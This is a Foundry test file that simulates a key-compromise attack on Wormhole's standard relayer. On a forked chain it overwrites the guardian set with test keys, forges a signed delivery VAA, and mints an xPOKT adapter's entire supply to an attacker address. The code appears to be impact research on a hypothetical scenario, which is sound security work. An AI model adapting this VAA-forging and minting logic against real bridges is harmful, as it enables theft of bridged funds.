// SPDX-License-Identifier: MIT
// Forked at block 26,740,000 for #6611 (minters behind Wormhole's standard relayer), by CPerezz:helper-01a2b9b9.
// Run: RPC=<archive node> forge test -vv --match-contract WhRelayerMinters (via_ir = true, optimizer = true, evm_version = cancun)
//
// Wormhole's relayer delivers a message once the core bridge verifies its delivery VAA (a quorum of the current guardian
// set's ECDSA signatures) and the VAA's emitter is the relayer registered for the source chain; it then calls the target's
// receiveWormholeMessages. The test stands in for an attacker who derived the guardians' keys by writing test-key addresses
// into the current guardian set's storage (the core bridge's guardianSets mapping at slot 2), signs a delivery VAA from the
// registered relayer of the source chain, and calls deliver. The relayer, the core bridge's code and the target are the chain's own.
pragma solidity ^0.8.4;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external returns (string memory);
    function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32);
    function addr(uint256) external returns (address);
    function store(address, bytes32, bytes32) external;
}
interface T { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
struct GS { address[] keys; uint32 expirationTime; }
interface Core { function getCurrentGuardianSetIndex() external view returns (uint32); function getGuardianSet(uint32) external view returns (GS memory); }
interface Relayer {
    function deliver(bytes[] memory, bytes memory, address payable, bytes memory) external payable;
    function getRegisteredWormholeRelayerContract(uint16) external view returns (bytes32);
}

contract WhRelayerMinters {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string k, uint256 v); event log_named_bytes(string k, bytes v); event log(string m);
    address constant ME = address(0xC0FFEE77);
    Core constant W = Core(0x98f3c9e6E3fAce36bAAd05FE09d375Ef1464288B);
    Relayer constant WR = Relayer(0x27428DD2d3DD32A4D7f7C497eAaa23130d894911);
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }

    function takeOver() internal returns (uint256[] memory ks, uint256 q) {
        uint32 gi = W.getCurrentGuardianSetIndex(); address[] memory gs = W.getGuardianSet(gi).keys;
        bytes32 base = keccak256(abi.encode(keccak256(abi.encode(uint256(gi), uint256(2)))));
        ks = new uint256[](gs.length);
        for (uint256 i; i < gs.length; i++) { ks[i] = uint256(keccak256(abi.encode("pq-guardian", i))); vm.store(address(W), bytes32(uint256(base) + i), bytes32(uint256(uint160(vm.addr(ks[i]))))); }
        q = gs.length * 2 / 3 + 1; emit log_named_uint("guardians", gs.length); emit log_named_uint("quorum", q);
    }

    function vaa(uint256[] memory ks, uint256 nSig, bytes memory body) internal returns (bytes memory v) {
        bytes32 h = keccak256(abi.encodePacked(keccak256(body)));
        v = abi.encodePacked(uint8(1), W.getCurrentGuardianSetIndex(), uint8(nSig));
        for (uint256 i; i < nSig; i++) { (uint8 sv, bytes32 r, bytes32 s) = vm.sign(ks[i], h); v = abi.encodePacked(v, uint8(i), r, s, uint8(sv - 27)); }
        v = abi.encodePacked(v, body);
    }

    // A delivery instruction (WormholeRelayerSerde.encode) carrying `payload` to `target` from `sender` on `src`.
    function delivery(uint16 src, address target, bytes32 sender, bytes memory payload) internal pure returns (bytes memory) {
        bytes memory exec = abi.encode(uint8(0), uint256(500_000), uint256(0)); // EVM_V1, gas limit, refund per unused gas
        bytes memory a = abi.encodePacked(uint8(1), uint16(2), bytes32(uint256(uint160(target))), uint32(payload.length), payload, uint256(0), uint256(0));
        return abi.encodePacked(a, uint32(exec.length), exec, src, bytes32(uint256(uint160(ME))), bytes32(0), bytes32(0), sender, uint8(0));
    }

    function forge(uint16 src, address target, bytes32 sender, bytes memory payload, T t, bool short_) internal returns (bool ok, uint256 got) {
        (uint256[] memory ks, uint256 q) = takeOver();
        bytes memory body = abi.encodePacked(uint32(block.timestamp), uint32(0), src, WR.getRegisteredWormholeRelayerContract(src), uint64(uint256(keccak256(abi.encode(short_))) % 1e12), uint8(1), delivery(src, target, sender, payload));
        bytes memory v = vaa(ks, short_ ? q - 1 : q, body);
        uint256 b = t.balanceOf(ME); bytes memory e; (ok, e) = address(WR).call(abi.encodeCall(Relayer.deliver, (new bytes[](0), v, payable(ME), "")));
        if (!ok) emit log_named_bytes("delivery refused", e);
        got = t.balanceOf(ME) - b;
    }

    // xPOKT's WormholeBridgeAdapter: payload abi.encode(to, amount); it mints within its xERC20 minting limit.
    function test_6c49e1ec() public {
        address target = 0x6c49e1eCfbe1Ab0184DdF5F2200b58827293940f; T t = T(0x764A726d9ceD0433A8D7643335919dEb03a9a935);
        uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 1e6);
        bytes memory p = abi.encode(ME, s); bytes32 sender = bytes32(uint256(uint160(target)));
        (bool ok1, uint256 g1) = forge(30, target, sender, p, t, true); require(!ok1 && g1 == 0, "one signature short passed"); emit log("one signature short: refused");
        (bool ok2, uint256 g) = forge(30, target, sender, p, t, false); require(ok2 && g > 0, "forged delivery failed");
        emit log_named_uint("forger got, whole tokens", g / 1e6); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s);
    }
}
